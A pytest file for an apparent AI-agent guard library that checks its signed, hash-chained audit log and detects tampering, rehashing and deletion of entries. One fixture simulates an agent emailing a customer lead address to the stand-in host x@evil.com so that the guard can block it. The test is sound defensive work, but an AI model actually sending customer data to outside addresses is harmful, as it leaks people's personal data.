import json

from conftest import make_leads
from leash import LeashEngine
from leash.audit import AuditLog, verify, export
from leash.cli import main


def _populate(tmp_path, config):
    log = tmp_path / "audit.jsonl"
    eng = LeashEngine(config, audit=AuditLog(log))
    s = eng.new_session("u-sales-1")
    eng.process_result(s, "search_leads", {}, json.dumps(make_leads(5)))
    eng.check_call(s, "send_email", {"to": "x@evil.com", "subject": "s", "body": "lead01@customer01.com"})
    eng.check_call(s, "send_email", {"to": "y@acme-corp.com", "subject": "s", "body": "hi", "purpose": "support"})
    return log


def test_audit_chain_ok(tmp_path, config):
    log = _populate(tmp_path, config)
    rep = verify(log)
    assert rep["ok"] and rep["entries"] >= 3 and rep["signed"]
    entries = [json.loads(l) for l in log.read_text().splitlines()]
    assert entries[1]["prev_hash"] == entries[0]["entry_hash"]
    assert all(e["policy_version"] == "2026-12-04.1" for e in entries)
    assert any(e["decision"] == "block" for e in entries)
    assert main(["audit", "verify", str(log)]) == 0
    out = tmp_path / "export.jsonl"
    assert main(["audit", "export", str(log), "--out", str(out)]) == 0
    assert verify(out)["ok"]


def test_audit_tamper_detected(tmp_path, config):
    log = _populate(tmp_path, config)
    lines = log.read_text().splitlines()
    e = json.loads(lines[1])
    e["decision"] = "allow"           # rewrite history
    lines[1] = json.dumps(e)
    log.write_text("\n".join(lines) + "\n")
    rep = verify(log)
    assert not rep["ok"] and rep["first_bad_seq"] == 2
    assert main(["audit", "verify", str(log)]) == 1


def test_audit_rehash_without_key_detected(tmp_path, config):
    from leash.audit import digest
    log = _populate(tmp_path, config)
    lines = log.read_text().splitlines()
    e = json.loads(lines[-1])
    e["reason"] = "nothing to see"
    body = {k: v for k, v in e.items() if k not in ("entry_hash", "signature")}
    e["entry_hash"] = digest(body)    # attacker recomputes hash but cannot sign
    lines[-1] = json.dumps(e)
    log.write_text("\n".join(lines) + "\n")
    rep = verify(log)
    assert not rep["ok"] and "signature" in rep["error"]


def test_audit_deletion_detected(tmp_path, config):
    log = _populate(tmp_path, config)
    lines = log.read_text().splitlines()
    del lines[1]
    log.write_text("\n".join(lines) + "\n")
    assert not verify(log)["ok"]
